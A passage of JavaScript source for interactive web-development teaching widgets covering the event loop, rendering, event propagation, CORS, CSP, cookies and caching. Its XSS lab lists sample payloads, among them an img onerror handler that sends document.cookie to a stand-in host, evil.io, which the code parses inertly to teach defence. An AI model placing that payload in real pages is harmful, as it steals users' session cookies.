    {l:2,s:['script','then'],w:[],mi:['() => log C'],ma:['() => log B'],o:'A',n:'The timer finished, so B’s callback waits in the task queue. The promise is already resolved, so its .then callback goes to the microtask queue.'},
    {l:3,s:['script','queueMicrotask'],w:[],mi:['() => log C','() => log D'],ma:['() => log B'],o:'A',n:'queueMicrotask also adds to the microtask queue, behind C.'},
    {l:4,s:['script','console.log(E)'],w:[],mi:['() => log C','() => log D'],ma:['() => log B'],o:'A E',n:'Synchronous again: logs E.'},
    {l:-1,s:['() => log C'],w:[],mi:['() => log D'],ma:['() => log B'],o:'A E C',n:'The script task finished and the stack is empty. Before anything else, the entire microtask queue drains. C runs first.'},
    {l:-1,s:['() => log D'],w:[],mi:[],ma:['() => log B'],o:'A E C D',n:'Then D. Any microtasks queued now would also run before moving on.'},
    {l:-1,s:[],w:[],mi:[],ma:['() => log B'],o:'A E C D',n:'Microtasks are empty. The browser can now render a frame if one is due: rAF callbacks, style, layout, paint.'},
    {l:-1,s:['() => log B'],w:[],mi:[],ma:[],o:'A E C D B',n:'Next task from the task queue: the setTimeout callback. Final output: A E C D B.'}
  ];
  stepper(b,S.length,(i,st)=>{const s=S[i];
    st.innerHTML=`<div class="code">${code.map((c,j)=>`<div class="${j===s.l?'on':''}">${esc(c)}</div>`).join('')}</div><div class="cols"><div class="col"><h4>Call stack</h4>${s.s.slice().reverse().map(x=>`<div class="item c1">${esc(x)}</div>`).join('')}</div><div class="col"><h4>Web APIs</h4>${s.w.map(x=>`<div class="item c4">${esc(x)}</div>`).join('')}</div><div class="col"><h4>Microtask queue</h4>${s.mi.map(x=>`<div class="item c3">${esc(x)}</div>`).join('')}</div><div class="col"><h4>Task queue</h4>${s.ma.map(x=>`<div class="item c2">${esc(x)}</div>`).join('')}</div></div><div class="out mono">Console: <b>${s.o||'(empty)'}</b></div><div class="step-note">${esc(s.n)}</div>`;});
};

VIZ.debounce=el=>{
  const b=hd(el,'Debounce vs throttle, live','Type in the box or press "Simulate typing". Each dot is an event; the lower lanes show when the wrapped function actually runs (300 ms).');
  b.innerHTML=`<div class="ctrls"><input type="text" id="db-in" placeholder="Type a search query" style="flex:1;min-width:180px"><button class="btn" id="db-sim">Simulate typing</button></div><div id="db-l"></div>`;
  const L=b.querySelector('#db-l');L.innerHTML=['Raw events','Debounced','Throttled'].map((t,i)=>`<div class="lane"><span>${t}</span><div class="track" id="db-t${i}"></div></div>`).join('')+'<p class="lbl" style="margin:6px 0 0">Window: last 5 seconds. Counts: <span id="db-c" class="mono"></span></p>';
  const ev=[[],[],[]];const WIN=5000;let t0,last=0,raf;
  const deb=(()=>{let t;return()=>{clearTimeout(t);t=setTimeout(()=>ev[1].push(performance.now()),300);};})();
  const thr=()=>{const n=performance.now();if(n-last>=300){last=n;ev[2].push(n);}};
  const fire=()=>{ev[0].push(performance.now());deb();thr();loop();};
  const loop=()=>{cancelAnimationFrame(raf);const tick=()=>{const now=performance.now();let any=false;
    ev.forEach((a,i)=>{const tr=b.querySelector('#db-t'+i);if(!tr)return;tr.innerHTML=a.filter(t=>now-t<WIN).map(t=>{any=true;return `<div style="position:absolute;top:7px;width:12px;height:12px;border-radius:50%;background:${['var(--mute)','var(--c3)','var(--c2)'][i]};left:calc(${(1-(now-t)/WIN)*100}% - 12px)"></div>`}).join('');});
    const c=b.querySelector('#db-c');if(c)c.textContent=`${ev[0].length} events → debounce ran ${ev[1].length}×, throttle ran ${ev[2].length}×`;
    if((any||now-(ev[0].slice(-1)[0]||0)<400)&&document.body.contains(b))raf=requestAnimationFrame(tick);};tick();};
  b.querySelector('#db-in').oninput=fire;
  b.querySelector('#db-sim').onclick=()=>{let k=0;const gaps=[90,110,80,120,100,90,700,80,100,90,110,95,800,100,90];const go=()=>{fire();if(k<gaps.length)setTimeout(go,gaps[k++]);};go();};
  loop();
};

VIZ.navigate=el=>{
  const b=hd(el,'From URL to first paint: a waterfall','Typical timings for a first visit over a decent 4G connection. Step through to build the waterfall.');
  const S=[['URL and cache check',0,5,'The browser parses the URL, checks the HSTS list (upgrading to https), then asks the service worker and HTTP cache. A fresh cached document would skip almost everything below.'],
    ['DNS lookup',5,35,'Resolve the hostname to an IP through the browser, OS and resolver caches. dns-prefetch and preconnect start this early for third-party hosts.'],
    ['TCP handshake',40,40,'SYN, SYN-ACK, ACK: one round trip before any data can flow. HTTP/3 replaces TCP with QUIC over UDP.'],
    ['TLS handshake',80,40,'TLS 1.3 needs one round trip to agree keys and verify the certificate. Repeat visits can resume with 0-RTT.'],
    ['Request → first byte',120,150,'GET / goes out with cookies. The server renders or reads from cache. TTFB = connection setup + server time + one round trip. Target under 800 ms.'],
    ['HTML download',270,60,'The HTML streams in. The parser and preload scanner start on the first bytes, not after the download completes.'],
    ['Parse, CSS, JS',300,220,'DOM and CSSOM build. Render-blocking CSS must arrive first. Classic scripts pause parsing; deferred ones run at the end.'],
    ['Layout, paint, composite',520,50,'Render tree → geometry → paint records → GPU layers. First Contentful Paint lands here. LCP follows when the hero image or main text renders.']];
  const total=600;
  stepper(b,S.length,(i,st)=>{st.innerHTML=S.map((s,j)=>`<div class="lane" style="opacity:${j<=i?1:.35}"><span style="width:150px">${s[0]}</span><div class="track"><div class="seg" style="left:${s[1]/total*100}%;width:${j<=i?Math.max(1.2,s[2]/total*100):0}%;background:${j<4?'var(--c2)':j<6?'var(--c1)':'var(--c3)'}"></div></div><span class="mono" style="width:56px;text-align:right;font-size:12.5px">${j<=i?s[2]+'ms':''}</span></div>`).join('')+`<div class="metric"><div><span>Elapsed</span><b>${S[i][1]+S[i][2]} ms</b></div><div><span>Phase</span><b style="font-size:16px">${i<4?'Connection':i<6?'Document':'Rendering'}</b></div></div><div class="step-note"><b>${esc(S[i][0])}.</b> ${esc(S[i][3])}</div>`;});
  const lg=document.createElement('div');lg.className='legend';lg.style.color='var(--mute)';lg.innerHTML='<span><i style="border-color:var(--c2)"></i>Network setup</span><span><i style="border-color:var(--c1)"></i>Document</span><span><i style="border-color:var(--c3)"></i>Rendering</span><span>Illustrative timings</span>';b.appendChild(lg);
};

VIZ.pipeline=el=>{
  const b=hd(el,'Which stages does a change re-run?','Pick what your code changes. Lit stages run again on the next frame; faded ones are skipped.');
  const ST=['JavaScript','Style','Layout','Paint','Composite'];
  const P={width:[1,1,1,1,1,'Geometry change: everything downstream reruns. Siblings and parents may move too.'],top:[1,1,1,1,1,'top and left are layout properties. Animating them means layout on every frame.'],font:[1,1,1,1,1,'font-size changes text metrics, so the line boxes re-layout.'],color:[1,1,0,1,1,'Visual only: no geometry change, so layout is skipped, but pixels must be repainted.'],shadow:[1,1,0,1,1,'box-shadow repaints, and large blurs are expensive to paint.'],transform:[1,1,0,0,1,'With its own layer, transform only re-composites, on the compositor thread. The cheapest animation.'],opacity:[1,1,0,0,1,'Same as transform: composite only.'],read:[1,1,1,0,0,'Reading offsetHeight right after a style write forces Style and Layout to run now, synchronously, in the middle of your JS. That’s a forced reflow.']};
  const row=document.createElement('div');row.className='flow';const note=document.createElement('div');note.className='step-note';
  const draw=k=>{const p=P[k];row.innerHTML=ST.map((s,i)=>`<div class="chip${p[i]?(i===4&&!p[2]&&!p[3]?' ok':' hot'):' off'}" style="min-width:104px;text-align:center">${s}</div>${i<4?'<span class="arw">→</span>':''}`).join('');note.textContent=p[5];};
  segs(b,'Change',[['width','width'],['top','top / left'],['font','font-size'],['color','color'],['shadow','box-shadow'],['transform','transform'],['opacity','opacity'],['read','read offsetHeight']],'width',draw);
  b.appendChild(row);b.appendChild(note);draw('width');
  const demo=el.ownerDocument.createElement('div');
  demo.innerHTML=`<style>@keyframes mvL{from{left:0}to{left:calc(100% - 44px)}}@keyframes mvT{from{transform:translateX(0)}to{transform:translateX(var(--d))}}<\/style><p class="viz-t" style="margin-top:22px">Try it: block the main thread</p><p class="viz-s">Both squares are CSS animations. Press the button to run a busy 1.5-second JS loop. The left-animated square freezes; the transform one usually keeps moving, because the compositor runs it.</p><div class="lane"><span>left</span><div class="track" style="height:48px;overflow:visible;background:var(--soft)"><div style="position:absolute;top:2px;width:44px;height:44px;border-radius:8px;background:var(--c3);animation:mvL 1.6s ease-in-out infinite alternate"></div></div></div><div class="lane"><span>transform</span><div class="track pl-t" style="height:48px;overflow:visible;background:var(--soft)"><div style="position:absolute;top:2px;left:0;width:44px;height:44px;border-radius:8px;background:var(--c2);will-change:transform;animation:mvT 1.6s ease-in-out infinite alternate"></div></div></div><div class="ctrls" style="margin-top:10px"><button class="btn pri" id="pl-block">Block main thread for 1.5s</button><span class="lbl" id="pl-st"></span></div>`;
  b.appendChild(demo);
  const setD=()=>{const t=demo.querySelector('.pl-t');if(t)t.style.setProperty('--d',(t.clientWidth-44)+'px');};setD();
  const ro=new ResizeObserver(setD);ro.observe(demo);
  demo.querySelector('#pl-block').onclick=()=>{const s=demo.querySelector('#pl-st');s.textContent='Main thread busy…';setTimeout(()=>{const e=performance.now()+1500;while(performance.now()<e){}s.textContent='Done. Did both squares keep moving?';},30);};
};

VIZ.propagation=el=>{
  const b=hd(el,'Capture, target, bubble','These are real listeners on real elements. Click the inner button and watch the event travel.');
  let stopAt='none',cap=true;
  const ctl=document.createElement('div');ctl.className='ctrls';ctl.innerHTML='<label class="toggle"><input type="checkbox" id="pg-cap" checked> Capture listeners</label>';b.appendChild(ctl);
  segs(b,'stopPropagation() at',[['none','nowhere'],['middle-b','middle (bubble)'],['middle-c','middle (capture)']],'none',v=>{stopAt=v;});
  const stage=document.createElement('div');
  stage.innerHTML=`<div data-n="outer" style="border:2px solid var(--c1);border-radius:14px;padding:14px 14px 18px;transition:background .2s"><span class="mono lbl">div.outer</span><div data-n="middle" style="border:2px solid var(--c2);border-radius:12px;padding:14px;margin-top:6px;transition:background .2s"><span class="mono lbl">div.middle</span><div style="margin-top:8px"><button data-n="inner" class="btn pri" style="transition:outline .2s">button.inner: click me</button></div></div></div>`;
  b.appendChild(stage);
  const log=document.createElement('div');log.className='seq';b.appendChild(log);
  b.querySelector('#pg-cap').onchange=e=>{cap=e.target.checked;};
  const nodes={outer:stage.querySelector('[data-n=outer]'),middle:stage.querySelector('[data-n=middle]'),inner:stage.querySelector('[data-n=inner]')};
  let q=[];
  nodes.outer.addEventListener('click',e=>{if(e.target.closest('[data-n=inner]')){q=[];setTimeout(play,0);}},true);
  const add=(n,phase,e)=>{if(!e.target.closest('[data-n=inner]'))return;q.push([n,phase]);if(phase==='capture'&&!cap)q.pop();if(n==='middle'&&((stopAt==='middle-b'&&phase==='bubble')||(stopAt==='middle-c'&&phase==='capture'&&cap))){e.stopPropagation();q.push(['middle','stopped']);}};
  ['outer','middle'].forEach(n=>{nodes[n].addEventListener('click',e=>add(n,'capture',e),true);nodes[n].addEventListener('click',e=>add(n,'bubble',e));});
  nodes.inner.addEventListener('click',e=>add('inner','target',e));
  const play=()=>{log.innerHTML='';const items=q.slice();let i=0;
    const nx=()=>{Object.values(nodes).forEach(x=>{x.style.background='';x.style.outline=''});if(i>=items.length)return;const [n,p]=items[i++];
      if(p==='stopped'){log.insertAdjacentHTML('beforeend',`<div><b style="color:var(--bad)">stopped</b><span>stopPropagation() at div.middle. Nothing further hears the event.</span></div>`);return;}
      const nd=nodes[n];if(n==='inner')nd.style.outline='3px solid var(--c4)';else nd.style.background='color-mix(in srgb,var(--c4) 25%,transparent)';
      log.insertAdjacentHTML('beforeend',`<div><b style="color:${p==='capture'?'var(--c1)':p==='target'?'var(--c4)':'var(--c2)'}">${p}</b><span class="mono">${n==='inner'?'button.inner':'div.'+n} · currentTarget</span></div>`);setTimeout(nx,550);};nx();};
};
VIZ.xss=el=>{
  const b=hd(el,'XSS lab: what each rendering method does with a payload','Nothing here executes. The payload is parsed in an inert document so you can see what innerHTML would have created.');
  const P=['<img src=x onerror="fetch(\'//evil.io?c=\'+document.cookie)">','<b>Hello</b> <script>steal()<\/script>','<a href="javascript:alert(1)">Profile</a>','Just a normal comment'];
  b.innerHTML=`<label><span class="lbl">User input (try your own)</span><input type="text" id="xs-in"></label><div class="ctrls" style="margin-top:10px"><span class="lbl">Payloads</span>${P.map((p,i)=>`<button class="btn" data-i="${i}">${['img onerror','script tag','javascript: URL','harmless'][i]}</button>`).join('')}</div><div id="xs-out" style="display:grid;grid-template-columns:repeat(auto-fit,minmax(230px,1fr));gap:12px"></div>`;
  const inp=b.querySelector('#xs-in');inp.value=P[0];
  const run=()=>{const v=inp.value;const doc=new DOMParser().parseFromString('<body>'+v+'</body>','text/html');
    const bad=[];doc.body.querySelectorAll('*').forEach(n=>{if(n.tagName==='SCRIPT')bad.push('<script> element (runs only via some sinks, but never trust it)');[...n.attributes].forEach(a=>{if(/^on/i.test(a.name))bad.push(a.name+' handler on <'+n.tagName.toLowerCase()+'>: runs automatically');if(/^(href|src|action|formaction)$/i.test(a.name)&&/^\s*javascript:/i.test(a.value))bad.push(a.name+'="javascript:…" runs on click');});});
    const clean=doc.body.cloneNode(true);clean.querySelectorAll('script,iframe,object,embed').forEach(n=>n.remove());clean.querySelectorAll('*').forEach(n=>[...n.attributes].forEach(a=>{if(/^on/i.test(a.name)||(/^(href|src|action)$/i.test(a.name)&&/^\s*javascript:/i.test(a.value)))n.removeAttribute(a.name);}));
    const box=(t,badge,cls,body)=>`<div style="border:1px solid var(--line);border-radius:12px;padding:12px"><p style="margin:0 0 8px;display:flex;justify-content:space-between;gap:8px;flex-wrap:wrap"><b style="font-size:14.5px">${t}</b><span class="badge ${cls}">${badge}</span></p>${body}</div>`;
    b.querySelector('#xs-out').innerHTML=box('el.innerHTML = input',bad.length?'XSS':'safe here',bad.length?'bad':'ok',bad.length?`<ul style="margin:0;padding-left:1.1em;font-size:13.5px">${bad.map(x=>`<li>${esc(x)}</li>`).join('')}</ul>`:'<p style="margin:0;font-size:13.5px;color:var(--mute)">No active content found, but this sink is still the wrong habit.</p>')+
      box('{input} in JSX / textContent','safe','ok',`<p style="margin:0 0 6px;font-size:13.5px;color:var(--mute)">Rendered as literal text:</p><div class="mono" style="font-size:12.5px;background:var(--soft);padding:8px;border-radius:8px;overflow-wrap:anywhere">${esc(v)}</div>`)+
      box('DOMPurify.sanitize(input)','sanitised','acc',`<p style="margin:0 0 6px;font-size:13.5px;color:var(--mute)">Markup kept, active parts removed:</p><div class="mono" style="font-size:12.5px;background:var(--soft);padding:8px;border-radius:8px;overflow-wrap:anywhere">${esc(clean.innerHTML)||'(empty)'}</div>`);};
  inp.oninput=run;b.onclick=e=>{const t=e.target.closest('[data-i]');if(t){inp.value=P[+t.dataset.i];run();}};run();
};

VIZ.csrf=el=>{
  const b=hd(el,'CSRF: does the bank cookie go along?','evil.com tries to make your browser call bank.com. Choose the cookie’s SameSite value and the attack technique.');
  let ss='None',tech='form',tok=false;
  const T={form:'Hidden form, auto-POST to /transfer',link:'Link click, top-level GET',img:'<img src="bank.com/transfer?to=evil">',fetch:'fetch() with credentials'};
  segs(b,'SameSite',[['None','None; Secure'],['Lax','Lax (default)'],['Strict','Strict']],ss,v=>{ss=v;draw()});
  segs(b,'Technique',Object.entries(T).map(([k,v])=>[k,v.split(',')[0].split(' to ')[0]]),tech,v=>{tech=v;draw()});
  const c=document.createElement('div');c.className='ctrls';c.innerHTML='<label class="toggle"><input type="checkbox" id="cs-tok"> Server requires a CSRF token</label>';b.appendChild(c);
  const st=document.createElement('div');b.appendChild(st);
  c.querySelector('input').onchange=e=>{tok=e.target.checked;draw()};
  const draw=()=>{const sent=ss==='None'||(ss==='Lax'&&tech==='link');const changes=tech!=='link';
    const win=sent&&!tok&&(tech!=='fetch'||true);
    let res,cls;
    if(!sent){res='Cookie not sent: the bank sees an anonymous request. Attack fails.';cls='ok';}
    else if(tok&&tech!=='link'){res='The cookie is sent, but the request lacks the secret token evil.com can’t read. Rejected.';cls='ok';}
    else if(tech==='link'){res='The cookie is sent on top-level GET navigation. Safe only if GET never changes state. A GET that transfers money is the bug.';cls='acc';}
    else if(tech==='fetch'){res='The cookie is sent and the request is processed, so the transfer happens. CORS only stops evil.com from reading the response, not from causing the side effect.';cls='bad';}
    else{res='The cookie is sent and the bank processes the transfer. Attack succeeds.';cls='bad';}
    st.innerHTML=`<div class="box3" style="margin-top:6px"><div class="who"><h4>evil.com</h4><p class="mono" style="font-size:12.5px">${esc(T[tech])}</p></div><div class="who" style="border-color:${sent?'var(--bad)':'var(--ok)'}"><h4>Your browser</h4><p>Cookie jar: <span class="mono">session=abc123; SameSite=${ss}</span></p><p style="margin-top:6px"><span class="badge ${sent?'bad':'ok'}">${sent?'cookie attached':'cookie withheld'}</span></p></div><div class="who"><h4>bank.com</h4><p>POST /transfer · ${changes?'state-changing':'GET navigation'}</p></div></div><div class="step-note" style="border-left-color:var(--${cls==='ok'?'ok':cls==='bad'?'bad':'acc2'})">${esc(res)}</div>`;void win;};
  draw();
};

VIZ.cors=el=>{
  const b=hd(el,'CORS simulator: will the browser let your JS read it?','Your page is https://app.com, calling https://api.com.');
  const s={m:'GET',ct:'none',h:'none',cred:false,acao:'exact',acac:false,meth:true};
  const box=document.createElement('div');
  const draw=()=>{const simpleCT=['none','text/plain','form-urlencoded'].includes(s.ct);const simple=['GET','HEAD','POST'].includes(s.m)&&simpleCT&&s.h==='none';
    const acaoOk=s.acao==='exact'||(s.acao==='*'&&!s.cred);const credOk=!s.cred||s.acac;
    const rows=[];let ok=true,reason='';
    if(!simple){rows.push(['→ OPTIONS','Preflight: Access-Control-Request-Method: '+s.m+(s.h!=='none'?', Request-Headers: '+s.h.toLowerCase():'')+(s.ct!=='none'&&!simpleCT?', content-type':'')]);
      const pfOk=acaoOk&&credOk&&s.meth;rows.push(['← 204',pfOk?'Allow-Origin: '+(s.acao==='exact'?'https://app.com':'*')+', Allow-Methods: '+s.m+(s.h!=='none'||!simpleCT?', Allow-Headers ok':''):'Preflight response fails the check']);
      if(!pfOk){ok=false;reason=!s.meth?'Allow-Methods doesn’t include '+s.m+'. The real request is never sent.':!acaoOk?(s.acao==='none'?'No Access-Control-Allow-Origin header.':'* isn’t allowed with credentials.'):'Credentials need Access-Control-Allow-Credentials: true.';}}
    if(ok){rows.push(['→ '+s.m,'Actual request'+(s.cred?' with cookies':'')+'. The server runs the handler.']);rows.push(['← 200',s.acao==='none'?'No CORS headers':'Allow-Origin: '+(s.acao==='exact'?'https://app.com':'*')+(s.acac?', Allow-Credentials: true':'')]);
      if(!acaoOk){ok=false;reason=s.acao==='none'?'The response has no Access-Control-Allow-Origin. The server did the work, but JS can’t read the result.':'Allow-Origin * isn’t valid for credentialed requests.';}
      else if(!credOk){ok=false;reason='A credentialed request without Allow-Credentials: true is blocked.';}}
    box.innerHTML=`<div class="metric"><div><span>Request type</span><b style="font-size:17px">${simple?'Simple':'Preflighted'}</b></div><div><span>JS can read response</span><b style="font-size:17px;color:${ok?'var(--ok)':'var(--bad)'}">${ok?'Yes':'Blocked'}</b></div></div><div class="seq">${rows.map(r=>`<div><b>${esc(r[0])}</b><span>${esc(r[1])}</span></div>`).join('')}</div><div class="step-note">${ok?'Passes. '+(simple?'Simple requests skip the preflight.':'The preflight approved it, then the real request ran.'):esc(reason)}</div>`;};
  const g=document.createElement('div');g.style.cssText='display:grid;grid-template-columns:repeat(auto-fit,minmax(280px,1fr));gap:0 20px';
  const L=document.createElement('div'),R=document.createElement('div');L.innerHTML='<p class="viz-t" style="font-size:14px">Request (app.com)</p>';R.innerHTML='<p class="viz-t" style="font-size:14px">Server config (api.com)</p>';
  segs(L,'Method',['GET','POST','PUT','DELETE'],s.m,v=>{s.m=v;draw()});
  segs(L,'Content-Type',[['none','none'],['form-urlencoded','form'],['text/plain','text'],['json','json']],s.ct,v=>{s.ct=v;draw()});
  segs(L,'Header',[['none','none'],['Authorization','Authorization'],['X-Custom','X-Custom']],s.h,v=>{s.h=v;draw()});
  segs(L,'credentials',[['0','omit'],['1','include']],'0',v=>{s.cred=v==='1';draw()});
  segs(R,'Allow-Origin',[['exact','https://app.com'],['*','*'],['none','missing']],s.acao,v=>{s.acao=v;draw()});
  segs(R,'Allow-Credentials',[['0','absent'],['1','true']],'0',v=>{s.acac=v==='1';draw()});
  segs(R,'Allow-Methods has it',[['1','yes'],['0','no']],'1',v=>{s.meth=v==='1';draw()});
  g.appendChild(L);g.appendChild(R);b.appendChild(g);b.appendChild(box);draw();
};

VIZ.csp=el=>{
  const b=hd(el,'CSP builder: what gets blocked?','Choose a policy and see how five real situations play out.');
  let mode='none',fa=false,obj=false;
  segs(b,'script-src',[['none','no CSP'],['self',"'self'"],['inline',"'self' 'unsafe-inline'"],['strict',"'nonce-r4nd' 'strict-dynamic'"]],mode,v=>{mode=v;draw()});
  const c=document.createElement('div');c.className='ctrls';c.innerHTML="<label class='toggle'><input type='checkbox' data-k='fa'> frame-ancestors 'none'</label><label class='toggle'><input type='checkbox' data-k='obj'> object-src 'none'</label>";b.appendChild(c);
  c.onchange=e=>{if(e.target.dataset.k==='fa')fa=e.target.checked;else obj=e.target.checked;draw();};
  const out=document.createElement('div');b.appendChild(out);
  const draw=()=>{const hdr=mode==='none'&&!fa&&!obj?'(no Content-Security-Policy header)':'Content-Security-Policy: '+[mode==='self'?"script-src 'self'":mode==='inline'?"script-src 'self' 'unsafe-inline'":mode==='strict'?"script-src 'nonce-r4nd' 'strict-dynamic'":'',obj?"object-src 'none'":'',fa?"frame-ancestors 'none'":''].filter(Boolean).join('; ');
    const R=[
      ['Injected <script>steal()<\/script> from XSS',mode==='none'||mode==='inline',0],
      ['Your own inline <script nonce="r4nd">',mode!=='self',1],
      ['Injected <script src="https://cdn.evil.io/x.js">',mode==='none',0],
      ['Inline onclick="…" handler',mode==='none'||mode==='inline',0],
      ['evil.com puts your page in an <iframe>',!fa,0],
      ['<object data="plugin.swf">',!obj,0]];
    out.innerHTML=`<pre style="white-space:pre-wrap"><code>${esc(hdr)}</code></pre><div class="tbl"><table><thead><tr><th>Situation</th><th>Result</th></tr></thead><tbody>${R.map(r=>`<tr><td>${esc(r[0])}</td><td><span class="badge ${r[1]===!!r[2]?'ok':'bad'}">${r[1]?'allowed':'blocked'}${r[2]&&!r[1]?' (breaks your app)':''}</span></td></tr>`).join('')}</tbody></table></div><div class="step-note">${mode==='inline'?"'unsafe-inline' defeats most of the point: injected inline scripts run again.":mode==='self'?"'self' blocks inline scripts, including your own, unless you move them to files. Host allowlists are also easy to bypass via JSONP or open redirects on allowed hosts.":mode==='strict'?'Strict CSP: only scripts carrying this response’s random nonce run, and scripts they load inherit trust through strict-dynamic. Injected markup has no nonce, so it’s blocked.':'Without a CSP the browser runs everything. Your only defence is never injecting.'}</div>`;};
  draw();
};

VIZ.storechooser=el=>{
  const b=hd(el,'Storage chooser','Answer four questions about the data.');
  const s={srv:'no',sens:'no',size:'small',life:'yes'};
  segs(b,'Must the server see it on every request?',[['yes','Yes'],['no','No']],s.srv,v=>{s.srv=v;draw()});
  segs(b,'Is it sensitive (a token or secret)?',[['yes','Yes'],['no','No']],s.sens,v=>{s.sens=v;draw()});
  segs(b,'How much data?',[['small','Under 4 KB'],['mid','Up to a few MB'],['large','Large, structured or files']],s.size,v=>{s.size=v;draw()});
  segs(b,'Must it survive closing the tab?',[['yes','Yes'],['no','No, this tab only']],s.life,v=>{s.life=v;draw()});
  const out=document.createElement('div');b.appendChild(out);
  const draw=()=>{let r,why,code;
    if(s.srv==='yes'){r='Cookie';why=s.sens==='yes'?'Set it from the server with HttpOnly; Secure; SameSite=Lax so JavaScript can’t read it.':'The only storage the browser sends automatically. Keep it small; it rides on every request.';code=`Set-Cookie: ${s.sens==='yes'?'__Host-session=…; HttpOnly; Secure; SameSite=Lax; Path=/':'locale=en-IN; Max-Age=31536000; Secure; SameSite=Lax'}`;}
    else if(s.sens==='yes'){r='Memory, or an httpOnly cookie';why='Any JS-readable storage is readable by XSS. Keep short-lived tokens in a variable and refresh through an httpOnly cookie.';code='let accessToken = null; // refreshed via httpOnly cookie on load';}
    else if(s.size==='large'){r='IndexedDB';why='Asynchronous, structured, indexed and quota-sized. For cached HTTP responses use the Cache API instead.';code="const db = await openDB('app', 1, { upgrade(db) { db.createObjectStore('notes', { keyPath: 'id' }); } });";}
    else if(s.life==='no'){r='sessionStorage';why='Scoped to this tab and cleared when it closes. Good for a multi-step form draft or a scroll position.';code="sessionStorage.setItem('checkout-step', '2');";}
    else{r='localStorage';why='Persistent, origin-wide and simple. Remember it’s synchronous and string-only: wrap it in try/catch and JSON.';code="localStorage.setItem('theme', JSON.stringify('dark'));";}
    out.innerHTML=`<div class="out" style="font-size:16px"><span class="lbl">Use</span><br><b style="font:800 24px Inter;color:var(--acc)">${r}</b><p style="margin:6px 0 0">${esc(why)}</p></div><pre><code>${esc(code)}</code></pre>`;};
  draw();
};

VIZ.cookie=el=>{
  const b=hd(el,'Cookie builder','Toggle attributes to build the Set-Cookie header and see who can read or receive the cookie.');
  const s={name:'session',http:true,sec:true,ss:'Lax',dom:'host',age:'session',part:false,host:false};
  const c=document.createElement('div');c.className='ctrls';c.innerHTML='<label class="toggle"><input type="checkbox" data-k="http" checked> HttpOnly</label><label class="toggle"><input type="checkbox" data-k="sec" checked> Secure</label><label class="toggle"><input type="checkbox" data-k="part"> Partitioned</label><label class="toggle"><input type="checkbox" data-k="host"> __Host- prefix</label>';b.appendChild(c);
  c.onchange=e=>{s[e.target.dataset.k]=e.target.checked;draw();};
  segs(b,'SameSite',['Strict','Lax','None'],s.ss,v=>{s.ss=v;draw()});
  segs(b,'Domain',[['host','host-only (omit)'],['wide','Domain=example.com']],s.dom,v=>{s.dom=v;draw()});
  segs(b,'Lifetime',[['session','session'],['7d','Max-Age=604800'],['1y','Max-Age=31536000']],s.age,v=>{s.age=v;draw()});
  const out=document.createElement('div');b.appendChild(out);
  const draw=()=>{const nm=(s.host?'__Host-':'')+s.name;const parts=[nm+'=abc123'];if(s.dom==='wide')parts.push('Domain=example.com');parts.push('Path=/');if(s.age!=='session')parts.push('Max-Age='+(s.age==='7d'?604800:31536000));if(s.sec)parts.push('Secure');if(s.http)parts.push('HttpOnly');parts.push('SameSite='+s.ss);if(s.part)parts.push('Partitioned');
    const errs=[];if(s.ss==='None'&&!s.sec)errs.push('SameSite=None without Secure: browsers reject this cookie.');if(s.host&&(!s.sec||s.dom==='wide'))errs.push('__Host- requires Secure, Path=/ and no Domain: rejected.');if(s.part&&!s.sec)errs.push('Partitioned requires Secure.');
    const ok=!errs.length;const Y=x=>`<span class="badge ${x?'ok':'bad'}">${x?'yes':'no'}</span>`;
    out.innerHTML=`<pre style="white-space:pre-wrap"><code>Set-Cookie: ${esc(parts.join('; '))}</code></pre>${errs.map(e=>`<div class="note" style="margin:8px 0"><b>Rejected.</b> ${esc(e)}</div>`).join('')}<div class="tbl"><table><tbody>
      <tr><td>document.cookie can read it (XSS can steal it)</td><td>${Y(ok&&!s.http)}</td></tr>
      <tr><td>Sent to api.example.com</td><td>${Y(ok&&s.dom==='wide')}</td></tr>
      <tr><td>Sent on a cross-site POST (CSRF vector)</td><td>${Y(ok&&s.ss==='None')}</td></tr>
      <tr><td>Sent when following a link from another site</td><td>${Y(ok&&s.ss!=='Strict')}</td></tr>
      <tr><td>Sent over plain http://</td><td>${Y(ok&&!s.sec)}</td></tr>
      <tr><td>Survives a browser restart</td><td>${Y(ok&&s.age!=='session')}</td></tr></tbody></table></div>`;};
  draw();
};

VIZ.layers=el=>{
  const b=hd(el,'Follow a request through the caches','Pick a scenario. The request travels right until a layer can answer it.');
  const L=[['Memory cache','in-page'],['Service worker','your code'],['HTTP disk cache','Cache-Control'],['CDN edge','shared, nearby'],['Origin server','app + DB']];
  const S={mem:[0,0,'Same image used twice on the page: answered from memory in about 0 ms.'],sw:[1,3,'The service worker’s fetch handler answers from the Cache API. It works offline too.'],fresh:[2,2,'Within max-age: served from disk with no network request. DevTools shows "(disk cache)".'],reval:[3,25,'Stale, so the browser revalidates with If-None-Match. The CDN replies 304 and the cached body is reused.'],cdn:[3,30,'Disk cache miss, CDN hit. One short round trip to a nearby edge.'],origin:[4,180,'Miss everywhere: full trip to the origin, which may itself query the database.']};
  const row=document.createElement('div');row.className='flow';const note=document.createElement('div');note.className='step-note';const met=document.createElement('div');met.className='metric';
  const draw=k=>{const [hit,ms,n]=S[k];row.innerHTML='<div class="chip"><b>Browser tab</b><small>fetch(/app.js)</small></div><span class="arw">→</span>'+L.map((l,i)=>`<div class="chip${i===hit?' ok':i<hit?' hot':' off'}"><b>${l[0]}</b><small>${i===hit?'answers here':i<hit?'miss, pass on':l[1]}</small></div>${i<L.length-1?'<span class="arw">→</span>':''}`).join('');met.innerHTML=`<div><span>Answered by</span><b style="font-size:16px">${L[hit][0]}</b></div><div><span>Typical latency</span><b>~${ms} ms</b></div>`;note.textContent=n;};
  segs(b,'Scenario',[['mem','Memory hit'],['sw','SW cache'],['fresh','Fresh HTTP cache'],['reval','Stale → 304'],['cdn','CDN hit'],['origin','Full miss']],'fresh',draw);
  b.appendChild(row);b.appendChild(met);b.appendChild(note);draw('fresh');
};

VIZ.httpcache=el=>{
  const b=hd(el,'HTTP cache simulator','The browser cached /api/products some time ago. Set the headers and the elapsed time, then see what happens on the next request.');
  const s={cc:'max-age=60',etag:true,changed:false,t:30};
  segs(b,'Cache-Control',[['max-age=60','max-age=60'],['no-cache','no-cache'],['no-store','no-store'],['swr','max-age=60, swr=120'],['immutable','max-age=1y, immutable']],s.cc,v=>{s.cc=v;draw()});
  const c=document.createElement('div');c.className='ctrls';c.innerHTML='<label class="toggle"><input type="checkbox" data-k="etag" checked> Response had an ETag</label><label class="toggle"><input type="checkbox" data-k="changed"> Content changed on server</label>';b.appendChild(c);
  c.onchange=e=>{s[e.target.dataset.k]=e.target.checked;draw()};
